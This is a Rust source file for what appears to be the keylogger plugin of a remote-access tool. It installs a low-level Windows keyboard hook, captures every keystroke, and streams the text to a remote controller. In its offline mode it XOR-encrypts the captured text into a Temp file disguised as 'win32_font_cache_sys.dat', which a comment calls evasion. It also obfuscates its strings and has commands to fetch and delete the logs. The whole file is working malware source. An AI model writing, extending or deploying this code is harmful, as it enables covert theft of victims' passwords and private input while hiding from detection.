use crate::plugins::Plugin;
use anyhow::Result;
use async_trait::async_trait;
use shared::models::keylogger::{KeyloggerAction, KeyloggerResponse};
use shared::protocol::command::{ACTION_KEYLOGGER, PLUGIN_KEYLOGGER};
use shared::protocol::response::ClientResponse;
use std::sync::atomic::{AtomicBool, Ordering};
use tokio::sync::mpsc;
use tokio::task;

#[cfg(windows)]
use windows::Win32::{
    Foundation::{HINSTANCE, HWND, LPARAM, LRESULT, WPARAM},
    System::Threading::GetCurrentThreadId,
    UI::{
        Input::KeyboardAndMouse::{
            GetKeyboardState, MapVirtualKeyW, MAPVK_VK_TO_VSC, ToUnicodeEx, GetKeyboardLayout, GetKeyState, GetAsyncKeyState
        },
        WindowsAndMessaging::{
            CallNextHookEx, DispatchMessageW, GetMessageW, SetWindowsHookExW,
            UnhookWindowsHookEx, HHOOK, MSG, WM_KEYDOWN, WM_SYSKEYDOWN,
            WH_KEYBOARD_LL, KBDLLHOOKSTRUCT, GetForegroundWindow, GetWindowThreadProcessId, PostThreadMessageW, WM_QUIT
        },
    },
};

static IS_LOGGING: AtomicBool = AtomicBool::new(false);
static IS_OFFLINE_LOGGING: AtomicBool = AtomicBool::new(false);
#[cfg(windows)]
static HOOK_THREAD_ID: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);

#[cfg(windows)]
fn is_any_logging_active() -> bool {
    IS_LOGGING.load(Ordering::SeqCst) || IS_OFFLINE_LOGGING.load(Ordering::SeqCst)
}

use std::sync::{Mutex, LazyLock};

#[cfg(windows)]
static KEY_CHANNEL: LazyLock<(std::sync::mpsc::Sender<String>, Mutex<std::sync::mpsc::Receiver<String>>)> = LazyLock::new(|| {
    let (s, r) = std::sync::mpsc::channel();
    (s, Mutex::new(r))
});

#[cfg(windows)]
static SENDER: LazyLock<Mutex<Option<tokio::sync::mpsc::Sender<ClientResponse>>>> = LazyLock::new(|| Mutex::new(None));

pub struct KeyloggerPlugin {
    response_sender: mpsc::Sender<ClientResponse>,
}

#[cfg(windows)]
fn get_offline_log_path() -> std::path::PathBuf {
    let mut path = std::env::temp_dir();
    // Evasion: save to Temp with an innocuous name, dynamically decrypted at runtime
    path.push(obf_macro::obf!("win32_font_cache_sys.dat"));
    path
}

#[cfg(windows)]
static DERIVED_KEY: std::sync::LazyLock<[u8; 8]> = std::sync::LazyLock::new(|| {
    use std::hash::{Hash, Hasher};
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    sysinfo::System::host_name().unwrap_or_default().hash(&mut hasher);
    hasher.finish().to_le_bytes()
});

#[cfg(windows)]
fn xor_encrypt_decrypt(data: &[u8]) -> Vec<u8> {
    data.iter()
        .enumerate()
        .map(|(i, b)| b ^ DERIVED_KEY[i % DERIVED_KEY.len()])
        .collect()
}

impl KeyloggerPlugin {
    #[must_use]
    pub fn new(response_sender: mpsc::Sender<ClientResponse>) -> Self {
        Self { response_sender }
    }

    #[cfg(windows)]
    fn start(&self) -> Result<KeyloggerResponse> {
        if IS_LOGGING.load(Ordering::SeqCst) {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is already running")));
        }

        let was_active = is_any_logging_active();
        IS_LOGGING.store(true, Ordering::SeqCst);
        let sender_clone = self.response_sender.clone();

        {
            let mut s = SENDER.lock().unwrap();
            *s = Some(sender_clone.clone());
        }

        if !was_active {
            task::spawn_blocking(move || {
                Self::hook_loop(sender_clone);
            });
        }

        Ok(KeyloggerResponse::Started)
    }

    #[cfg(windows)]
    fn stop(&self) -> Result<KeyloggerResponse> {
        if !IS_LOGGING.load(Ordering::SeqCst) {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is not running")));
        }
        
        IS_LOGGING.store(false, Ordering::SeqCst);
        
        let mut s = SENDER.lock().unwrap();
        *s = None;

        if !is_any_logging_active() {
            let tid = HOOK_THREAD_ID.swap(0, Ordering::SeqCst);
            if tid != 0 {
                unsafe { PostThreadMessageW(tid, WM_QUIT, WPARAM(0), LPARAM(0)).ok(); }
            }
        }

        Ok(KeyloggerResponse::Stopped)
    }

    #[cfg(windows)]
    fn start_offline(&self) -> Result<KeyloggerResponse> {
        if IS_OFFLINE_LOGGING.load(Ordering::SeqCst) {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Offline Keylogger is already running")));
        }

        let was_active = is_any_logging_active();
        IS_OFFLINE_LOGGING.store(true, Ordering::SeqCst);
        let sender_clone = self.response_sender.clone();
        
        if !was_active {
            task::spawn_blocking(move || {
                Self::hook_loop(sender_clone);
            });
        }

        Ok(KeyloggerResponse::OfflineStarted)
    }

    #[cfg(windows)]
    fn stop_offline(&self) -> Result<KeyloggerResponse> {
        if !IS_OFFLINE_LOGGING.load(Ordering::SeqCst) {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Offline Keylogger is not running")));
        }
        
        IS_OFFLINE_LOGGING.store(false, Ordering::SeqCst);

        if !is_any_logging_active() {
            let tid = HOOK_THREAD_ID.swap(0, Ordering::SeqCst);
            if tid != 0 {
                unsafe { PostThreadMessageW(tid, WM_QUIT, WPARAM(0), LPARAM(0)).ok(); }
            }
        }

        Ok(KeyloggerResponse::OfflineStopped)
    }

    #[cfg(windows)]
    fn hook_loop(sender: mpsc::Sender<ClientResponse>) {
        unsafe {
            HOOK_THREAD_ID.store(GetCurrentThreadId(), Ordering::SeqCst);
            let hook = SetWindowsHookExW(
                WH_KEYBOARD_LL,
                Some(Self::hook_callback),
                HINSTANCE(0),
                0,
            );

            if hook.is_err() {
                HOOK_THREAD_ID.store(0, Ordering::SeqCst);
                return;
            }

            let hhook = hook.unwrap();
            
            // Spawn background thread to periodically flush buffer and handle heavy IO/Crypto operations
            let sender_clone = sender.clone();
            std::thread::spawn(move || {
                loop {
                    std::thread::sleep(std::time::Duration::from_millis(100)); // 100ms for high responsiveness live streaming
                    if !is_any_logging_active() {
                        break;
                    }
                    
                    let mut buffer_to_send = String::new();
                    if let Ok(rx) = KEY_CHANNEL.1.try_lock() {
                        while let Ok(msg) = rx.try_recv() {
                            buffer_to_send.push_str(&msg);
                        }
                    }
                    
                    if !buffer_to_send.is_empty() {
                        if IS_OFFLINE_LOGGING.load(Ordering::SeqCst) {
                            use std::io::Write;
                            let path = get_offline_log_path();
                            let encrypted = xor_encrypt_decrypt(buffer_to_send.as_bytes());
                            
                            // Append encrypted chunks to file
                            if let Ok(mut file) = std::fs::OpenOptions::new()
                                .create(true)
                                .append(true)
                                .open(&path)
                            {
                                let _ = file.write_all(&encrypted);
                            }
                        } else {
                            // Live streaming mode
                            let resp = ClientResponse {
                                origin_plugin_id: PLUGIN_KEYLOGGER,
                                status: shared::protocol::response::ResponseStatus::Success,
                                message: None,
                                data: Some(bincode::serialize(&KeyloggerResponse::Keystrokes { buffer: buffer_to_send }).unwrap()),
                            };
                            let _ = sender_clone.blocking_send(resp);
                        }
                    }
                }
            });

            // Run message loop to keep hook active - must not block on heavy IO!
            let mut msg = MSG::default();
            while GetMessageW(&mut msg, HWND(0), 0, 0).into() {
                if !is_any_logging_active() {
                    break;
                }
                
                let _ = windows::Win32::UI::WindowsAndMessaging::TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }

            let _ = UnhookWindowsHookEx(hhook);
            HOOK_THREAD_ID.store(0, Ordering::SeqCst);
        }
    }

    #[cfg(windows)]
    unsafe extern "system" fn hook_callback(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT { unsafe {
        if code >= 0 && (wparam.0 as u32 == WM_KEYDOWN || wparam.0 as u32 == WM_SYSKEYDOWN) {
            let kbd_struct = &*(lparam.0 as *const KBDLLHOOKSTRUCT);
            let vk_code = kbd_struct.vkCode;
            
            let mut key_state = [0u8; 256];
            let _ = GetKeyboardState(&mut key_state);
            
            key_state[0x10] = (GetAsyncKeyState(0x10) >> 8) as u8; // VK_SHIFT
            key_state[0x11] = (GetAsyncKeyState(0x11) >> 8) as u8; // VK_CONTROL
            key_state[0x12] = (GetAsyncKeyState(0x12) >> 8) as u8; // VK_MENU (Alt)
            key_state[0x14] = GetKeyState(0x14) as u8; // VK_CAPITAL (Caps Lock)
            
            let scan_code = MapVirtualKeyW(vk_code, MAPVK_VK_TO_VSC);
            let mut char_buffer = [0u16; 5];
            
            let hwnd = GetForegroundWindow();
            let thread_id = GetWindowThreadProcessId(hwnd, None);
            let hkl = GetKeyboardLayout(thread_id);
            
            let res = ToUnicodeEx(
                vk_code,
                scan_code,
                &key_state,
                &mut char_buffer,
                4, // 4 = Do not change keyboard state (avoids breaking dead keys)
                hkl,
            );

            let mut out = String::new();

            if res > 0 {
                let chars = std::slice::from_raw_parts(char_buffer.as_ptr(), res as usize);
                out = String::from_utf16_lossy(chars);
            } else {
                // Handle special keys manually if ToUnicodeEx fails or for non-printable keys
                out = match vk_code {
                    0x08 => "[BACKSPACE]".to_string(),
                    0x09 => "[TAB]".to_string(),
                    0x0D => "\n".to_string(),
                    0x1B => "[ESC]".to_string(),
                    0x20 => " ".to_string(),
                    0x2E => "[DEL]".to_string(),
                    _ => "".to_string(),
                };
            }

            if !out.is_empty() {
                let _ = KEY_CHANNEL.0.send(out);
            }
        }
        CallNextHookEx(HHOOK(0), code, wparam, lparam)
    }}

    #[cfg(windows)]
    fn fetch_offline_logs(&self) -> Result<KeyloggerResponse> {
        use std::io::Read;
        let path = get_offline_log_path();
        if !path.exists() {
            return Ok(KeyloggerResponse::OfflineLogsFetched { data: Vec::new() });
        }
        
        if let Ok(mut file) = std::fs::File::open(&path) {
            let mut encrypted_data = Vec::new();
            if file.read_to_end(&mut encrypted_data).is_ok() {
                let decrypted_data = xor_encrypt_decrypt(&encrypted_data);
                return Ok(KeyloggerResponse::OfflineLogsFetched { data: decrypted_data });
            }
        }
        
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Failed to read offline log file")))
    }

    #[cfg(windows)]
    fn clear_offline_logs(&self) -> Result<KeyloggerResponse> {
        let path = get_offline_log_path();
        if path.exists() {
            if let Err(e) = std::fs::remove_file(path) {
                return Ok(KeyloggerResponse::Error(format!("Failed to delete offline log file: {}", e)));
            }
        }
        Ok(KeyloggerResponse::OfflineLogsCleared)
    }

    #[cfg(not(windows))]
    fn start(&self) -> Result<KeyloggerResponse> {
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is only supported on Windows")))
    }

    #[cfg(not(windows))]
    fn stop(&self) -> Result<KeyloggerResponse> {
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is only supported on Windows")))
    }
}

#[async_trait]
impl Plugin for KeyloggerPlugin {
    fn id(&self) -> u16 {
        PLUGIN_KEYLOGGER
    }

    fn name(&self) -> &'static str {
        "keylogger"
    }

    async fn handle_message(&self, action_id: u16, payload: &[u8]) -> Result<Option<Vec<u8>>> {
        if action_id == ACTION_KEYLOGGER {
            match bincode::deserialize::<KeyloggerAction>(payload) {
                Ok(req) => {
                    let response = match req {
                        #[cfg(windows)]
                        KeyloggerAction::Start => self.start()?,
                        #[cfg(windows)]
                        KeyloggerAction::Stop => self.stop()?,
                        #[cfg(windows)]
                        KeyloggerAction::StartOffline => self.start_offline()?,
                        #[cfg(windows)]
                        KeyloggerAction::StopOffline => self.stop_offline()?,
                        #[cfg(windows)]
                        KeyloggerAction::FetchOfflineLogs => self.fetch_offline_logs()?,
                        #[cfg(windows)]
                        KeyloggerAction::ClearOfflineLogs => self.clear_offline_logs()?,
                        #[cfg(not(windows))]
                        _ => KeyloggerResponse::Error("Keylogger is only supported on Windows".to_string()),
                    };
                    let encoded = bincode::serialize(&response)?;
                    Ok(Some(encoded))
                }
                Err(e) => {
                    tracing::error!("Failed to parse KeyloggerAction: {}", e);
                    let resp = KeyloggerResponse::Error(e.to_string());
                    Ok(Some(bincode::serialize(&resp)?))
                }
            }
        } else {
            Ok(None)
        }
    }
}
